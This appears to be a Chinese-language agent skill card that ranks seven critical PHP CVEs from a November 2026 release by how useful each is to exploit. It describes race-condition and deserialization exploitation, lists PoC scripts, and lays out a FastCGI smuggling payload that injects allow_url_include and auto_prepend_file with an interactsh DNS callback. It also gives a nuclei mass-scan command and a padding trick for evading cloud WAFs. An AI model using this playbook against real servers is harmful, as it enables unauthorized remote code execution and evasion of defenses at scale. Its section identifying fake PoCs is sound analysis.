---
name: php-2026-11-critical-wave
aliases: ["11月那批PHP高危怎么排", "PHP新漏洞先打哪个", "哪些PHP版本中招了", "这波PHP洞要不要跟进"]
description: "Use when triaging PHP 2026-11 critical CVE wave."
tags: [php, cve2026, phpaftershell, session, serializer, serializer-mismatch, upload-progress, unserialize, uaf, use-after-free, fastcgi, smuggling, request-smuggling, php-fpm, keep-conn, tzcache, backtrace, fatal-error-backtrace, magic-method, __call, __callStatic, shutdown, session-shutdown, worker-reuse, pop-chain, 致命错误回溯, 魔术方法, 会话关闭, 序列化错配, 请求走私, 时区缓存, 会话文件, 126714, 115560, 129474, 129496, 129182, 129481, 129289]
---

# PHP 2026-11-19 安全释放 — 7 个 Critical 一次分清

PHP 2026-11-19 发了 17 条 advisory，7 条 Critical。**这 7 个不是一回事**，别平均用力。

## 0. 分档（先看这张，决定往哪下手）

| 档 | CVE | 状态 | 下手价值 |
|---|---|---|---|
| **A** | CVE-2026-126714 phpAfterShell | 4 版公开 PoC，TP5 POP 链打通 | 最高：默认配置 + PHP 4.1.0 起全中 + php2shell 补丁杀不掉 |
| **A** | CVE-2026-115560 serializer mismatch | 2 套独立 PoC + Docker lab + 15/15 证据 | 高：双条牛（服务端 + 应用 ini_set） |
| **B** | CVE-2026-129289 FPM smuggling | BLS active 模板 = 全链 | 高但需前端 `FCGI_KEEP_CONN`；免内存破坏 |
| **C** | CVE-2026-129474 magic method UAF | 仅版本检测 | 低：官方说 RCE 未演示 |
| **C** | CVE-2026-129182 fatal backtrace UAF | 仅版本检测 | 低：同上 + 双非默认前置 |
| **C** | CVE-2026-129481 session shutdown UAF | 仅版本检测 | 低：同上 |
| **D** | CVE-2026-129496 tzcache UAF | abraxas 仓 PoC | 中：需启动期 error_log + NTS |

**一句话**：从 126714 / 115560 下手；129289 先验前端配置；C 档三个只能打崩 worker。

## 1. 版本矩阵（唯一硬判据）

```
8.2  <=8.2.35  ->  8.2.36
8.3  <=8.3.36  ->  8.3.37
8.4  <=8.4.27  ->  8.4.28
8.5  <=8.5.12  ->  8.5.13
```

读取面：`X-Powered-By` / `Server` / `?phpinfo` / 报错页 / `composer.lock` / `/CHANGELOG`。

## 2. CVE-2026-126714 — phpAfterShell（9.2）

GHSA-fm2m-fjf5-v3cp。CWE-367 / CWE-662。**PHP 4.1.0 起就存在**。

前置：`session.save_handler=files`（默认）+ `session.upload_progress.enabled=1`（默认）+ 应用有 POP 链。

机制：`ps_files_write()` 里 `pwrite()` 与 `ftruncate()` 不原子。worker 在两步之间被 OOM/SIGKILL → 磁盘留「新前缀 ‖ 旧尾巴」→ 下次 `session_start()` 把残留当新 record 解析 → 任意反序列化。

两个 Variant：
- **A**：`ftruncate(0)` 在 pwrite 前，`|R|>=|C|` → 留 `R[0:k] ‖ C[k:]`。校准用 cgroup 内存压力（2 MiB 粗槽 + 100 KiB–4 MiB 细请求 + 双 lane barrier + 32 KiB 采样）；partial prefix 集中在 2/4/5.5 MiB（写缓冲 5.96 MiB）；第 11 次请求命中。
- **B**：pwrite 后 ftruncate，`|R|<|C|` → 留 `R ‖ C[|R|:]`。校准用 multipart 字段名 `[x]` 深度耗 CPU，硬超时切在两条 syscall 之间；粒子滤波 52.8% → 88.4%，第 10 次命中。

判据（三请求法）：同一 SID 依次 carrier → replacement → consumer，consumer 里 `$_SESSION['evil']` 拿到对象即成立。

PoC：`/root/TGSEC-Qtzuu/domains/0day-exploits/php-2026-11/126714-phpaftershell/`
- `evenomn_http_attack.py` 纯 HTTP 远程 OOM 竞态（R_p=34M, R_final=38M 不触发 ftruncate；X 落 SHORT 24M 区；`note = b"C"*off + blob + b"c"*(LONG-off-len(blob))`）
- `evenomn_tp_chain_builder.php` ThinkPHP 5.0.24 POP 链 3 KB 实测打通
- `evenomn_verify_unit.py` 单请求验证（不靠竞态）
- `leonewton_memdisclosure.py` 内存泄露原语：从响应体读回 worker 内存（Heartbleed 等价）
- `leonewton_TECHNICAL.md` 三阶段：heap leak → forged HashTable → `pDestructor` 调 `zend_hash_destroy`

**关键**：php2shell（CVE-2026-109618/109619）补丁只堵回调内对象激活（转 `__PHP_Incomplete_Class`），文件写路径没动 → 打过 php2shell 的机器照样中。

## 3. CVE-2026-115560 — serializer mismatch（9.2）

GHSA-658j-r8rw-q6mx。CWE-436。

三个前置必须同时成立：
1. 服务端 `session.serialize_handler` = `php_binary` 或 `php_serialize`
2. 应用在 `session_start()` **之前** `ini_set()` 切到 `php`
3. `session.upload_progress.enabled=1`（默认开）

根因链：
```
写: php_session_rfc1867_callback -> MULTIPART_EVENT_FILE_START -> php_rinit_session(0)
    PS(serializer) 从服务端 ini 解析（php_serialize）
写: php_session_rfc1867_update() -> php_session_flush(1)
    session 立即落盘，含 upload_progress_<value> 作为原始未净化数组键
    （| 合法，因为 php_serialize 键带长度前缀）
读: ini_set('session.serialize_handler','php') -> OnUpdateSerializer
读: session_start() -> PS_SERIALIZER_DECODE_FUNC(php)
    按第一个 | 切 key|serialized，那个 | 在攻击者键里 -> php_var_unserialize 跑攻击者字节
pop: PHP_VAR_UNSERIALIZE_DESTROY(var_hash)
    成功和失败路径都跑 -> __destruct 即使整体 decode 返回 FAILURE 也触发
```

实际 session 文件：
```
a:1:{s:56:"upload_progress_|O:9:"LabGadget":1:{s:3:"cmd";s:2:"id";}";a:5:{s:10:"start_time";i:1792774742;...}}
                            ^ php handler 在这里切
```

cleanup 竞态：`cleanup=1` 时 `MULTIPART_EVENT_END` 删 key，所有解析出口都走 `fileupload_done:`，客户端 abort 没用 → payload 只在上传在途存活。files handler 只在 initialize→flush 持 `flock(LOCK_EX)`，上传期间不阻塞并发读；慢速灌 2–4 MiB @ 16 KiB/0.1–0.15 s → 13–38 s 窗口。

PoC：`115560-serializer-mismatch/`
- `googlesky_poc.py`(253 行) + `googlesky_exploit.py`(264 行)，`php:8.4.27-apache`（已打全 PHP2Shell）验证仍中
- `b63_exploit_readable.py`(346 行) / `b63_exploit_opt.py`(286 行) 第二套独立实现
- `b63_evidence/` 10 份：`03-direct-rce-cleanup0.txt`、`04-race-rce-default-cleanup.txt`、`08-reliability-15-of-15.txt`、`09-key-length-ceiling.txt`、`10-exit-code-matrix.txt`
- 4 套 ini：`b63_vuln.ini` / `b63_vuln-serialize.ini` / `b63_hardened-noupload.ini` / `b63_default-cleanup.ini`

## 4. CVE-2026-129289 — PHP-FPM FastCGI smuggling（9.2）

GHSA-qc49-hpvq-g2w6。CWE-444。**无需内存破坏的未授权 RCE**。

三个前置：
1. FPM 低于 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13
2. 前端发 `FCGI_KEEP_CONN` 并复用上游：nginx `fastcgi_keep_conn on` **且** `keepalive N;`，或 Apache `mod_proxy_fcgi` + `enablereuse=on`
3. 有打开 `php://input` 但不读完的路径（PSR-7 前端控制器典型，Slim 4）

BLS active 模板打法（7 请求）：
```
multipart/form-data; boundary=x
  part_head（无名 part，rfc1867 在 5120 字节后 bail）
  + repeat("A", 5081)      <- 凑到 offset 5120
  + forged_pre             <- 3 条伪造 FastCGI record
  + padding(interactsh, "#", 96, "suffix")
  + forged_post
```
三条 record：
1. `KEEP_CONN` + 不存在脚本 + `PHP_ADMIN_VALUE allow_url_include=On` + `auto_prepend_file=data://text/plain,<stub>`
2. `KEEP_CONN` + `/usr/local/lib/php/PEAR.php`（官方 Docker 自带）
3. `flags=0` + `/usr/share/php/PEAR.php`（发行版 php-pear）

stub 两件事：解析 interactsh 域名（**DNS 回调 = 铁证**）+ 注册 shutdown 函数给自己发 `SIGQUIT`（worker 干完当前请求就退，master 起干净的 → 清掉注入的 `allow_url_include=On`）。

`#` 填充到 96 字节的作用：interactsh URL 长度不固定，填充后**所有 FastCGI 长度字段恒定**，payload 不用重算。

matcher：`interactsh_protocol == dns`。排除：前端关连接 / `pm.max_requests=1`。

PoC：`129289-fpm-smuggling/bls_nuclei-template-active.yaml`（全链）、`bls_nuclei-template.yaml`（版本差分）。

## 5. C 档三个 — 只版本检测，RCE 未演示

### 129474 magic method backtrace UAF（GHSA-8mjj-2r7p-4hg2）
**8.5.0–8.5.12 仅限 8.5**。进入 `__call()`/`__callStatic()` 收集参数时取 fatal backtrace，可能收到已释放陈旧值；该内存被请求数据复用后当活值 → 内存破坏。前置 `fatal_error_backtraces=1` + `zend.exception_ignore_args=0`。8.5.12 引入延迟分配失败处理让 fatal error 在进 magic method 时报告。

### 129182 fatal backtrace repopulation UAF（GHSA-2fjv-p558-g82m）
**8.5.0–8.5.12 仅限 8.5**。CVE-2026-109619 的不完整修复。executor 已清理后 INI 恢复期抛 fatal error → 重新填充 `last_fatal_error_backtrace` → 请求堆释放 → 后续请求在 executor init **前**发诊断时用陈旧 backtrace。

两个独立非默认前置（真实门槛）：
1. shutdown 期 fatal error：路径级 `max_memory_limit` 覆盖（只能管理员配）**或** 全局 `zlib.output_compression=1` + 路径级 `zlib.output_compression=0` + `output_handler=ob_gzhandler`（**这三个 `.user.ini` 能设**）
2. 后续请求在 executor init 前发诊断：Apache per-directory 配置，或 FPM 仅当前端发 `PHP_VALUE`/`PHP_ADMIN_VALUE`

缓解：`fatal_error_backtraces=0` + 重启全部 worker。EPSS 11%。

### 129481 session shutdown UAF（GHSA-g3vh-838c-65v7）
**8.3.0–8.3.36 / 8.4.0–8.4.27 / 8.5.0–8.5.12**（8.2 不受影响，没那个字段）。CVE-2026-109619 的另一处不完整修复。session 启动记录脚本文件名；shutdown 期销毁 session 变量时若应用回调（用户 stream wrapper 的 `stream_close()`）抛 fatal error，指针在请求内存释放后保留；后续请求二次释放。**要求文件名分配在请求内存 → 脚本未被 OPcache 缓存**。

## 6. CVE-2026-129496 — tzcache UAF（9.2）

GHSA-gr4f-wgx5-jpfv。启动期 warning 把 timezone cache 分配在 startup memory 后释放。全新 FPM / mod_php worker 的早期请求 warning（`max_input_vars` 超限）读/改已释放缓存。

前置：**启动期有 warning 落进 `error_log` 文件**（不是 syslog）+ NTS 构建。FPM/mod_php worker 从父进程继承 stale reference，窗口持续到该 worker 完成首个正常请求，回收后重现。

缓解（不升级）：修掉启动期 warning 的配置错误/弃用项，或错误改送 syslog 后重启 PHP。

## 7. 假 PoC 清单

### LLCForge/CVE-2026-129289 — 纯伪
- `exploit_direct_fpm()`：直连 FPM socket 发 FCGI_PARAMS 塞 `REQUEST_URI` → **直连 FPM 本来就能设任意参数**，跟漏洞无关
- `exploit_via_http()`：`Content-Length: 999` 只发 10 字节 body；payload 存在 `bleed_padding` 变量里**从未传输**，是死代码

### LLCForge/CVE-2026-129496 — 方向相反
把根因写成「多线程 FPM + `gc_collect_cycles` 竞争」，官方是 NTS + 启动期 error_log；CVSS 写 3.1/7.5 官方是 4.0/9.2。

**判别法**：看 PoC 有没有实现**该洞特有的原语**。直连后端 socket 设任意参数、CL 声明与实际不符 —— 这些任何环境都能做的噪音，不是漏洞。

## 8. nuclei 批量扫

模板在 `/root/TGSEC-Qtzuu/domains/0day-exploits/php-2026-11/nuclei/`（10 个 CVE / 15 个模板）。

```bash
nuclei -l urls.txt -nmhe -timeout 25 \
  -t nuclei/126714/ -t nuclei/115560/ -t nuclei/129289/ \
  -t nuclei/129474/ -t nuclei/129182/ -t nuclei/129481/ -t nuclei/129496/
```

四个坑：
- **`-nmhe` 必须加**：不然一个慢 POST 超时会按模板逐个丢 host，把版本命中一起丢掉
- **喂 post-redirect URL**（`httpx -fr` 的最终 URL），upload-progress POST 不跟随重定向
- upload-progress 探针**开头带 135 KB 垃圾字段**：WAF 只检前 128 KB（Cloudflare / Azure WAF / Akamai / AWS WAF / Cloud Armor），不填充就被 403，看起来跟 upload progress 关闭一模一样
- `version-hidden-upload-progress-on` 结果**必须重探一次**：应用自己间歇性设 `PHPSESSID` 会假阳

## 9. 打之前三件事

1. **判版本**：落受影响区间才有意义
2. **判可达面**：126714 看 `session.save_handler=files` + upload progress（默认都开）；115560 看服务端 `php_serialize`/`php_binary` + 应用运行时切 `php`；129289 看前端 `FCGI_KEEP_CONN` + `php://input` 路径
3. **判 gadget**：126714 / 115560 都要应用内 POP 链。ThinkPHP 5.0.24 已验证（`evenomn_tp_chain_builder.php`）；Laravel / Symfony / Drupal / Joomla 用 phpggc 对应链

## 10. 交叉卡

- `php-session-splice-rce` — 126714 主卡（机制细节 + 校准法）
- `php-session-handler-gap-rce` — 115560 主卡（配置分叉，任意版本无补丁）
- `php-tzcache-uaf-rce` — 129496 主卡（含 LLCForge 剔除备注）
- `cve-php2shell` — 109618/109619，本波的前序
- `cve-precondition-triage` — 先证触发面再打
